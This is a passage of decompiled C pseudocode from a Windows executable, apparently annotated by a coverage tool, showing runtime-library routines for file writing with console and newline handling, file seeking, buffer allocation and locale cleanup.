      *(int *)v3 = v4;
      sub_40f58e();
      return (unsigned __int8)v4;
    }
    *(_WORD *)a1 = 0;
  }
  v3 = sub_40f63d();
  v4 = 22;
  *(int *)v3 = v4;
  sub_40f58e();
  return (unsigned __int8)v4;
}


int __cdecl sub_4117f0(int a1)
{
  int v1;

  v1 = a1;
  while (*(_WORD *)v1 != 0) {
    // never ran
    v1 += 2;
  }
  return (v1 + 2 - a1 >> 1) - 1;
}


void __cdecl sub_411dfa(void)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = dword_45a39c;
  if (v1 != -1) {
    // never ran
    sub_412749(v1);
    dword_45a39c = -1;
  }
  for (v2 = (int)&dword_45a3f0; v2 < (int)&off_45a510; v2 += 8) {
    // never ran
    v3 = *(int *)v2;
    if (v3 != 0 && *(int *)(v2 + 4) != 1) {
      DeleteCriticalSection(v3);
      sub_40e65e(v3);
      *(int *)v2 = 0;
    }
  }
  for (v4 = (int)&dword_45a3f0; v4 < (int)&off_45a510; v4 += 8) {
    // never ran
    if (*(int *)v4 != 0 && *(int *)(v4 + 4) == 1) {
      DeleteCriticalSection(*(int *)v4);
    }
  }
  return;
}


int __cdecl sub_412447(int a1)
{
  int v1;
  int v2;

  if (a1 >= 0) {
    // never ran
    if (a1 < 3) {
      v1 = dword_45ca28;
      dword_45ca28 = a1;
      return v1;
    }
    if (a1 == 3) {
      return dword_45ca28;
    }
  }
  v2 = sub_40f63d();
  *(int *)v2 = 22;
  sub_40f58e();
  return -1;
}


int __cdecl sub_412749(int a1)
{
  int v1;

  v1 = dword_45e024 ^ dword_45a210;
  if (v1 == 0) {
    // never ran
    return TlsFree(a1);
  }
  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v1)(0, 0, a1);
}


int __fastcall sub_4128a0(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int var_8_1;

  var_8_1 = a1;
  v1 = dword_45a3e0;
  if (v1 <= -1) {
    // never ran
    v2 = dword_45e094 ^ dword_45a210;
    var_8_1 = 0;
    if (v2 == 0) {
      v1 = 0;
    }
    else {
      v3 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))v2)(&var_8_1, a2,&var_8_1, 0);
      if (v3 != 122) {
        v1 = 0;
      }
      else {
        v1 = 1;
      }
    }
    dword_45a3e0 = v1;
  }
  return v1 > 0;
}


int __cdecl sub_412bfd(int a1)
{

  return Sleep(a1);
}


int __cdecl sub_412c0b(int a1)
{
  int process;

  process = GetCurrentProcess();
  return TerminateProcess(process, a1);
}


int __cdecl sub_412c20(int a1)
{

  SetUnhandledExceptionFilter(0);
  return UnhandledExceptionFilter(a1);
}


void __cdecl sub_412ee4(void)
{

  dword_45e004 = 0;
  return;
}


int __cdecl sub_413125(void)
{

  return (int)&off_45a510;
}


int __cdecl sub_413201(int a1)
{
  int v1;

  if (a1 != 0) {
    // never ran
    return *(int *)(a1 + 16);
  }
  v1 = sub_40f63d();
  *(int *)v1 = 22;
  sub_40f58e();
  return -1;
}


int __cdecl sub_413225(int a1)
{
  int v1;
  int v2;

  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_45e0c8 > (unsigned int)a1) {
      return (int)*(char *)(*(int *)((a1 >> 5) * 4 + (int)&dword_45c820) + ((a1 & 0x1f) << 6) + 4) & 0x40;
    }
    v1 = sub_40f63d();
    *(int *)v1 = 9;
    sub_40f58e();
    return 0;
  }
  v2 = sub_40f63d();
  *(int *)v2 = 9;
  return 0;
}


int __cdecl sub_413279(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 < 0 || dword_45e0c8 <= (unsigned int)a1) {
      v1 = sub_40f609();
      *(int *)v1 = 0;
    }
    else {
      v2 = a1 >> 5;
      v3 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)(v2 * 4 + (int)&dword_45c820) + v3 + 4) & 1) != 0) {
        sub_418888(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)(v2 * 4 + (int)&dword_45c820) + v3 + 4) & 1) == 0) {
          v4 = sub_40f63d();
          *(int *)v4 = 9;
          v5 = sub_40f609();
          *(int *)v5 = 0;
          v6 = -1;
        }
        else {
          v6 = sub_413368(a1, a2, a3);
        }
        sub_413340(a1);
        return v6;
      }
      v7 = sub_40f609();
      *(int *)v7 = 0;
    }
    v8 = sub_40f63d();
    *(int *)v8 = 9;
    sub_40f58e();
  }
  else {
    // never ran
    v9 = sub_40f609();
    *(int *)v9 = 0;
    v10 = sub_40f63d();
    *(int *)v10 = 9;
  }
  return -1;
}


int __cdecl sub_413340(int a1)
{

  return sub_418d44(a1);
}


int __cdecl sub_413368(unsigned int a1, int a2, unsigned int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int code_page;
  int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;
  unsigned __int16 v19;
  int v20;
  int v21;
  int v22;
  char v23;
  int v24;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int v30;
  int error_code;
  int v32;
  int v33;
  int v34;
  int v35;
  int v36;
  int v37;
  int v38;
  int v39;
  int v40;
  int v41;
  int v42;
  int v43;
  int v44;
  int v45;
  int v46;
  unsigned int v47;
  unsigned int v48;
  int v49;
  int v50;
  unsigned int v51;
  unsigned __int16 v52;
  int v53;
  int length;
  int v55;
  int v56;
  int v57;
  int v58;
  int v59;
  unsigned int v60;
  int v61;
  unsigned int v62;
  unsigned __int16 v63;
  int v64;
  int v65;
  int v66;
  int v67;
  unsigned int v68;
  int v69;
  unsigned __int8 v70;
  int v71;
  unsigned int v72;
  int v73;
  int v74;
  int v75;
  int v76;
  int v77;
  int v78;
  int v79;
  int v80;
  int v81;
  int v82;
  int v83;
  _BYTE var_1B20 [6936];

  *(int *)((int)var_1B20 + 0x60) = 0;
  *(_DWORD *)((int)var_1B20 + 0x54) = a1;
  *(int *)((int)var_1B20 + 0x4c) = a2;
  *(int *)((int)var_1B20 + 0x5c) = 0;
  if (a3 == 0) {
    // never ran
    return 0;
  }
  if (a2 != 0) {
    // never ran
    v1 = (int)a1 >> 5;
    v2 = ((int)a1 & 0x1f) << 6;
    *(int *)((int)var_1B20 + 0x44) = v1;
    v3 = *(int *)(v1 * 4 + (int)&dword_45c820);
    *(int *)((int)var_1B20 + 0x40) = v2;
    v4 = (unsigned __int8)((char)(*(char *)(v2 + v3 + 36) * 2) >> 1);
    if (v4 == 2 || v4 == 1) {
      if ((a3 & 1) != 0) {
        v5 = sub_40f609();
        *(int *)v5 = 0;
        v6 = sub_40f63d();
        *(int *)v6 = 22;
        sub_40f58e();
        v7 = -1;
        return v7;
      }
      a1 = *(int *)((int)var_1B20 + 0x54);
    }
    if ((unsigned __int8)(*(_BYTE *)(v2 + v3 + 4) & 0x20) != 0) {
      *(int *)((int)var_1B20 + 0x1c) = 2;
      *(int *)((int)var_1B20 + 0x18) = 0;
      *(__int64 *)((int)var_1B20 + 0x10) = a1;
      sub_413cc9(v2,*(int *)((int)var_1B20 + 0x10),*(int *)((int)var_1B20 + 0x14), 0, 2);
    }
    v8 = *(int *)((int)var_1B20 + 0x54);
    *(int *)((int)var_1B20 + 0x1c) = v8;
    v9 = sub_413225(v8);
    if (v9 != 0 && *(char *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820) + 4) <= -1) {
      v10 = sub_411c4a();
      v11 = *(int *)(*(int *)(v10 + 108) + 168);
      *(int *)((int)var_1B20 + 0x1c) = (int)var_1B20 + 0x34;
      *(int *)((int)var_1B20 + 0x58) = (unsigned int)(v11 == 0);
      v12 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
      *(int *)((int)var_1B20 + 0x18) = v12;
      v13 = GetConsoleMode(v12,(int)var_1B20 + 0x34);
      if (v13 != 0 && (*(int *)((int)var_1B20 + 0x58) == 0 || v4 != 0)) {
        code_page = GetConsoleCP();
        v15 = *(int *)((int)var_1B20 + 0x4c);
        *(int *)((int)var_1B20 + 0x54) = 0;
        *(int *)((int)var_1B20 + 0x2c) = code_page;
        *(int *)((int)var_1B20 + 0x50) = 0;
        *(int *)((int)var_1B20 + 0x48) = v15;
        *(int *)((int)var_1B20 + 0x5c) = 0;
        *(int *)((int)var_1B20 + 0x30) = 10;
        v16 = 0;
        v17 = 0;
        v18 = 0;
        while (v18 < a3) {
          *(int *)((int)var_1B20 + 0x58) = 0;
          if (v4 != 0) {
            if (v4 == 1 || v4 == 2) {
              v19 = *(_WORD *)v15;
              v16 = v19;
              *(int *)((int)var_1B20 + 0x50) = v16;
              v15 += 2;
              *(int *)((int)var_1B20 + 0x58) = (unsigned int)(v19 == *(_WORD *)((int)var_1B20 + 0x30));
              v18 = *(_DWORD *)((int)var_1B20 + 0x5c) + 2;
              *(int *)((int)var_1B20 + 0x48) = v15;
              *(_DWORD *)((int)var_1B20 + 0x5c) = v18;
            }
            if (v4 != 1 && v4 != 2) {
              continue;
            }
            *(int *)((int)var_1B20 + 0x1c) = v16;
            v20 = sub_418ec3(v16, v16);
            v16 = *(int *)((int)var_1B20 + 0x50);
            if ((unsigned __int16)v20 != (unsigned __int16)v16) {
              goto LABEL_41379e;
            }
            v21 = (int)v17 + 2;
            if (*(int *)((int)var_1B20 + 0x58) == 0) {
              v17 = v21;
            }
            else {
              *(int *)((int)var_1B20 + 0x1c) = 13;
              *(int *)((int)var_1B20 + 0x50) = 13;
              v22 = sub_418ec3(v16, 13);
              v16 = *(int *)((int)var_1B20 + 0x50);
              if ((unsigned __int16)v22 != (unsigned __int16)v16) {
                v17 = v21;
                goto LABEL_41379e;
              }
              (*(int *)((int)var_1B20 + 0x60))++;
              v17 += 3;
            }
          }
          else {
            v23 = *(char *)v15;
            v24 = *(int *)((int)var_1B20 + 0x40);
            *(int *)((int)var_1B20 + 0x34) = (unsigned int)(v23 == 10);
            v25 = *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820);
            *(int *)((int)var_1B20 + 0x58) = v25;
            if (*(int *)(v24 + v25 + 56) == 0) {
              *(int *)((int)var_1B20 + 0x1c) = v23;
              v26 = sub_416ba1((int)v23);
              if (v26 != 0) {
                v27 = *(int *)((int)var_1B20 + 0x48);
                v28 = *(int *)((int)var_1B20 + 0x4c) - v27 + (int)a3;
                if (v28 == 0 || v28 == 1) {
                  v29 = *(int *)((int)var_1B20 + 0x40);
                  v30 = *(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820;
                  *(_BYTE *)(v29 + *(int *)v30 + 52) = *(_BYTE *)v27;
                  *(int *)(v29 + *(int *)v30 + 56) = 1;
                  v17++;
                  error_code = 0;
                  goto LABEL_4138b5;
                }
                *(int *)((int)var_1B20 + 0x1c) = 2;
                *(int *)((int)var_1B20 + 0x18) = v27;
                *(int *)((int)var_1B20 + 0x14) = (int)var_1B20 + 0x50;
                v32 = sub_418e5f((int)var_1B20 + 0x50, v27, 2);
                if (v32 == -1) {
                  error_code = 0;
                  goto LABEL_4138b5;
                }
                (*(int *)((int)var_1B20 + 0x5c))++;
                v33 = *(int *)((int)var_1B20 + 0x48) + 1;
                goto LABEL_4135e5;
              }
              *(int *)((int)var_1B20 + 0x1c) = 1;
              *(int *)((int)var_1B20 + 0x18) = *(int *)((int)var_1B20 + 0x48);
            }
            else {
              v34 = v24 + v25;
              *(_BYTE *)((int)var_1B20 + 0x1b10) = *(_BYTE *)(v34 + 52);
              *(char *)((int)var_1B20 + 0x1b11) = v23;
              *(int *)((int)var_1B20 + 0x1c) = 2;
              *(int *)(v34 + 56) = 0;
              *(int *)((int)var_1B20 + 0x18) = (int)var_1B20 + 0x1b10;
            }
            *(int *)((int)var_1B20 + 0x14) = (int)var_1B20 + 0x50;
            v35 = sub_418e5f((int)var_1B20 + 0x50,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            if (v35 == -1) {
              error_code = 0;
              goto LABEL_4138b5;
            }
            v33 = *(int *)((int)var_1B20 + 0x48);
LABEL_4135e5:
            (*(int *)((int)var_1B20 + 0x5c))++;
            *(int *)((int)var_1B20 + 0x1c) = 0;
            *(int *)((int)var_1B20 + 0x18) = 0;
            *(int *)((int)var_1B20 + 0x14) = 5;
            *(int *)((int)var_1B20 + 0x48) = v33 + 1;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
            *(int *)((int)var_1B20 + 0xc) = 1;
            *(int *)((int)var_1B20 + 8) = (int)var_1B20 + 0x50;
            *(__int64 *)var_1B20 = *(_DWORD *)((int)var_1B20 + 0x2c);
            v36 = WideCharToMultiByte(*(int *)var_1B20,*(int *)((int)var_1B20 + 4),(int)var_1B20 + 0x50, 1,(int)var_1B20 + 0x1b10, 5, 0, 0);
            *(int *)((int)var_1B20 + 0x58) = v36;
            if (v36 == 0) {
              error_code = 0;
              goto LABEL_4138b5;
            }
            *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x54);
            *(int *)((int)var_1B20 + 0x14) = v36;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
            v37 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
            *(int *)((int)var_1B20 + 0xc) = v37;
            v38 = WriteFile(v37,(int)var_1B20 + 0x1b10, v36,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            if (v38 == 0) {
              goto LABEL_41379e;
            }
            v39 = *(int *)((int)var_1B20 + 0x60);
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c) + (unsigned int)v39;
            if (*(int *)((int)var_1B20 + 0x54) < *(int *)((int)var_1B20 + 0x58)) {
              error_code = 0;
              goto LABEL_4138bb;
            }
            if (*(int *)((int)var_1B20 + 0x34) != 0) {
              *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x54);
              *(int *)((int)var_1B20 + 0x14) = 1;
              *(_BYTE *)((int)var_1B20 + 0x1b10) = 13;
              *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x1b10;
              v40 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
              *(int *)((int)var_1B20 + 0xc) = v40;
              v41 = WriteFile(v40,(int)var_1B20 + 0x1b10, 1,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
              if (v41 == 0) {
                goto LABEL_41379e;
              }
              if (*(int *)((int)var_1B20 + 0x54) < 1) {
                error_code = 0;
                goto LABEL_4138b5;
              }
              (*(int *)((int)var_1B20 + 0x60))++;
              v17++;
            }
            v16 = *(int *)((int)var_1B20 + 0x50);
          }
          v18 = *(int *)((int)var_1B20 + 0x5c);
          v15 = *(int *)((int)var_1B20 + 0x48);
        }
        error_code = 0;
        goto LABEL_4138b5;
      }
    }
    v42 = *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820);
    v43 = *(int *)((int)var_1B20 + 0x40);
    if (*(char *)(v43 + v42 + 4) > -1) {
      *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
      *(_DWORD *)((int)var_1B20 + 0x14) = a3;
      v44 = *(int *)((int)var_1B20 + 0x4c);
      *(int *)((int)var_1B20 + 0x10) = v44;
      v45 = *(int *)(v43 + v42);
      *(int *)((int)var_1B20 + 0xc) = v45;
      v46 = WriteFile(v45, v44, a3,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
      if (v46 != 0) {
        v17 = *(int *)((int)var_1B20 + 0x3c);
        error_code = 0;
        goto LABEL_4138b5;
      }
      v17 = 0;
    }
    else {
      v47 = *(_DWORD *)((int)var_1B20 + 0x4c);
      *(int *)((int)var_1B20 + 0x50) = 0;
      if (v4 != 0) {
        if (v4 != 2) {
          *(_DWORD *)((int)var_1B20 + 0x54) = v47;
          *(int *)((int)var_1B20 + 0x30) = 10;
          while (true) {
            *(int *)((int)var_1B20 + 0x34) = 0;
            v48 = v47 - *(int *)((int)var_1B20 + 0x4c);
            v49 = *(int *)((int)var_1B20 + 0x54);
            v50 = (int)var_1B20 + 0x64;
            for (v51 = 0; v51 < 1704 && v48 < a3; v51 += 2) {
              v52 = *(_WORD *)v49;
              v49 += 2;
              *(int *)((int)var_1B20 + 0x54) = v49;
              if (v52 == *(_WORD *)((int)var_1B20 + 0x30)) {
                *(int *)((int)var_1B20 + 0x1c) = 13;
                *(_WORD *)v50 = 13;
                v50 += 2;
                v51 += 2;
                v49 = *(int *)((int)var_1B20 + 0x54);
              }
              *(_WORD *)v50 = v52;
              v48 += 2;
              v50 += 2;
            }
            *(int *)((int)var_1B20 + 0x1c) = 0;
            *(int *)((int)var_1B20 + 0x18) = 0;
            *(int *)((int)var_1B20 + 0x14) = 3413;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0xdb8;
            v53 = (v50 - ((int)var_1B20 + 0x64)) / 2;
            *(int *)((int)var_1B20 + 0xc) = v53;
            *(int *)((int)var_1B20 + 8) = (int)var_1B20 + 0x64;
            *(int *)((int)var_1B20 + 4) = 0;
            *(int *)var_1B20 = 65001;
            length = WideCharToMultiByte(65001, 0,(int)var_1B20 + 0x64, v53,(int)var_1B20 + 0xdb8, 3413, 0, 0);
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c);
            error_code = *(int *)((int)var_1B20 + 0x50);
            *(int *)((int)var_1B20 + 0x58) = length;
            if (length == 0) {
              break;
            }
            *(int *)((int)var_1B20 + 0x5c) = 0;
            v55 = 0;
            while (true) {
              v56 = length - v55;
              *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
              *(int *)((int)var_1B20 + 0x14) = v56;
              v57 = (int)var_1B20 + v55 + 3512;
              *(int *)((int)var_1B20 + 0x10) = v57;
              v58 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
              *(int *)((int)var_1B20 + 0xc) = v58;
              v59 = WriteFile(v58, v57, v56,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
              if (v59 == 0) {
                break;
              }
              v55 = *(int *)((int)var_1B20 + 0x5c) + *(int *)((int)var_1B20 + 0x3c);
              length = *(int *)((int)var_1B20 + 0x58);
              *(int *)((int)var_1B20 + 0x5c) = v55;
              if (v55 >= length) {
                goto LABEL_413b13;
              }
            }
            error_code = GetLastError();
            *(int *)((int)var_1B20 + 0x50) = error_code;
            length = *(int *)((int)var_1B20 + 0x58);
            v55 = *(int *)((int)var_1B20 + 0x5c);
LABEL_413b13:
            if (v55 < length) {
              goto LABEL_4138b5;
            }
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            v17 = v47 - *(_DWORD *)((int)var_1B20 + 0x4c);
            *(_DWORD *)((int)var_1B20 + 0x5c) = v17;
            if (v17 >= a3) {
              goto LABEL_4138b5;
            }
          }
        }
        else {
          *(int *)((int)var_1B20 + 0x30) = 10;
          while (true) {
            *(int *)((int)var_1B20 + 0x34) = 0;
            *(int *)((int)var_1B20 + 0x1c) = 13;
            v60 = v47 - *(int *)((int)var_1B20 + 0x4c);
            v61 = (int)var_1B20 + 0x710;
            for (v62 = 0; v62 < 5118 && v60 < a3; v62 += 2) {
              v63 = *(_WORD *)v47;
              if (v63 == *(_WORD *)((int)var_1B20 + 0x30)) {
                *(int *)((int)var_1B20 + 0x60) += 2;
                *(_WORD *)v61 = 13;
                v61 += 2;
                v62 += 2;
              }
              *(_WORD *)v61 = v63;
              v60 += 2;
              v47 += 2;
              v61 += 2;
            }
            *(_DWORD *)((int)var_1B20 + 0x58) = v47;
            v64 = v61 - ((int)var_1B20 + 0x710);
            *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
            *(int *)((int)var_1B20 + 0x14) = v64;
            *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x710;
            v65 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
            *(int *)((int)var_1B20 + 0xc) = v65;
            v66 = WriteFile(v65,(int)var_1B20 + 0x710, v64,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
            v17 = *(_DWORD *)((int)var_1B20 + 0x5c);
            error_code = *(int *)((int)var_1B20 + 0x50);
            if (v66 == 0) {
              break;
            }
            v67 = *(int *)((int)var_1B20 + 0x3c);
            v17 += (unsigned int)v67;
            *(_DWORD *)((int)var_1B20 + 0x5c) = v17;
            if (v67 < v64) {
              goto LABEL_4138b5;
            }
            v47 = *(_DWORD *)((int)var_1B20 + 0x58);
            if (v47 - *(_DWORD *)((int)var_1B20 + 0x4c) >= a3) {
              goto LABEL_4138b5;
            }
          }
        }
      }
      else {
        *(_DWORD *)((int)var_1B20 + 0x54) = v47;
        v17 = 0;
        while (true) {
          *(int *)((int)var_1B20 + 0x58) = 0;
          v68 = v47 - *(int *)((int)var_1B20 + 0x4c);
          v69 = (int)var_1B20 + 0x710;
          while (a3 > v68) {
            v70 = *(_BYTE *)v47;
            *(_BYTE *)((int)var_1B20 + 0x3b) = v70;
            *(int *)((int)var_1B20 + 0x54) = v47 + 1;
            v71 = *(int *)((int)var_1B20 + 0x58);
            if (v70 == 10) {
              (*(int *)((int)var_1B20 + 0x60))++;
              *(_BYTE *)v69 = 13;
              v69++;
              v71++;
            }
            *(_BYTE *)v69 = *(_BYTE *)((int)var_1B20 + 0x3b);
            v69++;
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            v72 = (unsigned int)v71 + 1;
            *(_DWORD *)((int)var_1B20 + 0x58) = v72;
            v68++;
            if (v72 >= 0x13ff) {
              goto LABEL_41384e;
            }
          }
LABEL_41384e:
          v73 = v69 - ((int)var_1B20 + 0x710);
          *(__int64 *)((int)var_1B20 + 0x18) = (unsigned __int64)((unsigned int)var_1B20 + 0x3c);
          *(int *)((int)var_1B20 + 0x14) = v73;
          *(int *)((int)var_1B20 + 0x10) = (int)var_1B20 + 0x710;
          v74 = *(int *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820));
          *(int *)((int)var_1B20 + 0xc) = v74;
          v75 = WriteFile(v74,(int)var_1B20 + 0x710, v73,*(int *)((int)var_1B20 + 0x18),*(int *)((int)var_1B20 + 0x1c));
          if (v75 == 0) {
            break;
          }
          v76 = *(int *)((int)var_1B20 + 0x3c);
          v17 += (unsigned int)v76;
          if (v76 >= v73) {
            v47 = *(_DWORD *)((int)var_1B20 + 0x54);
            if (v47 - *(_DWORD *)((int)var_1B20 + 0x4c) < a3) {
              continue;
            }
          }
          error_code = *(int *)((int)var_1B20 + 0x50);
          goto LABEL_4138b5;
        }
      }
    }
LABEL_41379e:
    error_code = GetLastError();
LABEL_4138b5:
    v39 = *(int *)((int)var_1B20 + 0x60);
LABEL_4138bb:
    if (v17 != 0) {
      v7 = v17 - v39;
      return v7;
    }
    if (error_code == 0) {
      v77 = *(int *)((int)var_1B20 + 0x4c);
      if ((unsigned __int8)(*(_BYTE *)(*(int *)((int)var_1B20 + 0x40) + *(int *)(*(int *)((int)var_1B20 + 0x44) * 4 + (int)&dword_45c820) + 4) & 0x40) != 0 && *(_BYTE *)v77 == 26) {
        v7 = 0;
        return v7;
      }
      v78 = sub_40f63d();
      *(int *)v78 = 28;
      v79 = sub_40f609();
      *(int *)v79 = 0;
    }
    else {
      *(int *)((int)var_1B20 + 0x1c) = 5;
      if (error_code != 5) {
        *(int *)((int)var_1B20 + 0x1c) = error_code;
        sub_40f61c(error_code);
      }
      else {
        v80 = sub_40f63d();
        *(int *)v80 = 9;
        v81 = sub_40f609();
        *(int *)v81 = 5;
      }
    }
    v7 = -1;
    return v7;
  }
  v82 = sub_40f609();
  *(int *)v82 = 0;
  v83 = sub_40f63d();
  *(int *)v83 = 22;
  sub_40f58e();
  return -1;
}


__int64 __cdecl sub_413bcd(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  int v4;
  __int64 v5;
  int v6;
  int v7;
  int v8;
  int v9;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_45e0c8 > (unsigned int)a1) {
      v1 = a1 >> 5;
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)(v1 * 4 + (int)&dword_45c820) + v2 + 4) & 1) != 0) {
        sub_418888(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)(v1 * 4 + (int)&dword_45c820) + v2 + 4) & 1) == 0) {
          v3 = sub_40f63d();
          *(int *)v3 = 9;
          v4 = sub_40f609();
          *(int *)v4 = 0;
          v5 = -1;
        }
        else {
          v5 = sub_413cc9(a1, a1, a2, a3, a4);
        }
        sub_413c9f(a1);
        return v5;
      }
    }
    v6 = sub_40f609();
    *(int *)v6 = 0;
    v7 = sub_40f63d();
    *(int *)v7 = 9;
    sub_40f58e();
  }
  else {
    // never ran
    v8 = sub_40f609();
    *(int *)v8 = 0;
    v9 = sub_40f63d();
    *(int *)v9 = 9;
  }
  return -1;
}


int __cdecl sub_413c9f(int a1)
{

  return sub_418d44(a1);
}


__int64 __cdecl sub_413cc9(int a1, int a2, int a3, int a4, int a5)
{
  typedef struct {
    int f_0;
    int f_4;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  LocalFrame frame;

  frame.f_4 = a1;
  frame.f_0 = a1;
  v1 = sub_418b45(a2);
  if (v1 != -1) {
    // never ran
    v2 = SetFilePointerEx(v1, a3, a4,&frame, a5);
    if (v2 != 0) {
      v3 = *(int *)((a2 >> 5) * 4 + (int)&dword_45c820) + ((a2 & 0x1f) << 6) + 4;
      *(_BYTE *)v3 &= 253;
      return *(__int64 *)&frame;
    }
    error_code = GetLastError();
    sub_40f61c(error_code);
  }
  else {
    // never ran
    v5 = sub_40f63d();
    *(int *)v5 = 9;
  }
  return -1;
}


int __cdecl sub_413d3c(int a1)
{
  int v1;
  unsigned int v2;

  dword_45cb80++;
  v1 = sub_4170a1(4096);
  *(int *)(a1 + 8) = v1;
  if (v1 == 0) {
    // never ran
    *(int *)(a1 + 12) |= 4;
    *(int *)(a1 + 8) = a1 + 20;
    *(int *)(a1 + 24) = 2;
  }
  else {
    // never ran
    *(int *)(a1 + 12) |= 8;
    *(int *)(a1 + 24) = 4096;
  }
  v2 = *(_DWORD *)(a1 + 8);
  *(__int64 *)a1 = v2;
  return v2;
}


void __cdecl sub_41600c(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;

  v1 = *(int *)(a1 + 132);
  if (v1 != 0 && v1 != (int)&dword_45af18) {
    // never ran
    v2 = *(int *)(a1 + 120);
    if (v2 != 0 && *(int *)v2 == 0) {
      v3 = *(int *)(a1 + 128);
      if (v3 != 0 && *(int *)v3 == 0) {
        sub_40e65e(v3);
        sub_4191b6(*(int *)(a1 + 132));
      }
      v4 = *(int *)(a1 + 124);
      if (v4 != 0 && *(int *)v4 == 0) {
        sub_40e65e(v4);
        sub_41968b(*(int *)(a1 + 132));
      }
      sub_40e65e(*(int *)(a1 + 120));
      sub_40e65e(*(int *)(a1 + 132));
    }
  }
  v5 = *(int *)(a1 + 136);
  if (v5 != 0 && *(int *)v5 == 0) {
    // never ran
    sub_40e65e(*(int *)(a1 + 140) - 254);
    sub_40e65e(*(int *)(a1 + 148) - 128);
    sub_40e65e(*(int *)(a1 + 152) - 128);
    sub_40e65e(*(int *)(a1 + 136));
  }
  v6 = *(int *)(a1 + 156);
  if (v6 != (int)&off_45acb8 && *(int *)(v6 + 176) == 0) {
    // never ran
    sub_419930(v6);
    sub_40e65e(*(int *)(a1 + 156));
  }
  v7 = a1 + 28;
  v8 = a1 + 160;
  for (v9 = 6; v9 != 0; v9--) {
    // never ran
    if (*(int *)(v7 - 8) != (int)&byte_45acb4) {
      v10 = *(int *)v7;
      if (v10 != 0 && *(int *)v10 == 0) {
        sub_40e65e(v10);
        sub_40e65e(*(int *)v8);
      }
    }
    if (*(int *)(v7 - 12) != 0) {
      v11 = *(int *)(v7 - 4);
      if (v11 != 0 && *(int *)v11 == 0) {
        sub_40e65e(v11);
      }
    }
    v7 += 16;
    v8 += 4;
  }
  sub_40e65e(a1);
  return;
}


int __cdecl sub_416166(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  if (a1 == 0) {
    // never ran
    return a1;
  }
  _InterlockedExchangeAdd((int *)a1,-1);
  v1 = *(int *)(a1 + 120);
  if (v1 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v1,-1);
  }
  v2 = *(int *)(a1 + 128);
  if (v2 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v2,-1);
  }
  v3 = *(int *)(a1 + 124);
  if (v3 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v3,-1);
  }
